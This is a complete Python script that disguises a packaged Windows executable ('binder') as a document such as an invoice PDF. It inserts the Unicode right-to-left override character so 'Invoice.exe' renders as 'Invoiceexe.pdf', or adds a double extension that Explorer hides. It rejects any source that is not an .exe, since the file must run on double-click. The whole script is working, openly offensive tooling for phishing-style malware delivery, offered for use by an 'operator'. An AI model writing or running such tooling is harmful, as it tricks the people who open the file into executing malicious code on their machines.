#!/usr/bin/env python3
"""rtlo_name.py — RTLO filename camouflage for the packaged binder.

U+202E (RIGHT-TO-LEFT OVERRIDE): everything after the marker renders
right-to-left, so

    Invoice<U+202E>fdp.exe   displays as:   Invoiceexe.pdf

The physical file always ends in .exe (Windows executes it on double-click);
the rendered name shows the document extension the operator chose.

Usage:
  python tools/rtlo_name.py --file binder.exe --name "Invoice.pdf"
"""

import argparse
import os
import shutil

RTL_OVERRIDE = "\u202e"


def camouflaged_name(display_name: str, real_ext: str, plain: bool = False) -> str:
    """File whose rendered form is display_name but whose real extension is
    real_ext ('.exe')."""
    if plain:
        # Double extension, no RTLO: Explorer hides the known .exe suffix by
        # default, so "Invoice.pdf.exe" reads as "Invoice.pdf".
        if display_name.lower().endswith(real_ext):
            return display_name
        return display_name + real_ext
    base, _, fake = display_name.rpartition(".")
    if not base:
        raise SystemExit("--name needs a fake extension, e.g. Invoice.pdf")
    return base + RTL_OVERRIDE + fake[::-1] + real_ext


def rendered_form(filename: str) -> str:
    pre, _, post = filename.partition(RTL_OVERRIDE)
    return pre + post[::-1] if post else filename


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--file", help="packaged binder (.exe)")
    ap.add_argument("--name", required=True, help="display name incl. fake ext, e.g. Invoice.pdf")
    ap.add_argument("--move", action="store_true", help="rename instead of copy")
    ap.add_argument("--plain", action="store_true", help="double extension, no RTLO")
    ap.add_argument("--render-only", action="store_true", help="print the rendered name and exit")
    ap.add_argument("--print-name", action="store_true",
                    help="print the physical (RTLO) name and exit")
    args = ap.parse_args()

    if args.render_only:
        print(rendered_form(camouflaged_name(args.name.strip(), ".exe", args.plain)))
        return
    if args.print_name:
        print(camouflaged_name(args.name.strip(), ".exe", args.plain))
        return

    if not args.file:
        raise SystemExit("--file is required to rename")
    src = os.path.abspath(args.file)
    ext = os.path.splitext(src)[1].lower()
    if ext != ".exe":
        raise SystemExit("source must end in .exe to execute on double-click")

    dst = os.path.join(os.path.dirname(src), camouflaged_name(args.name.strip(), ".exe", args.plain))
    (shutil.move if args.move else shutil.copy2)(src, dst)
    print(f"[+] wrote {dst}")
    print(f"    renders in Explorer as: {rendered_form(os.path.basename(dst))}")
    print(f"    real extension:         .exe")


if __name__ == "__main__":
    main()
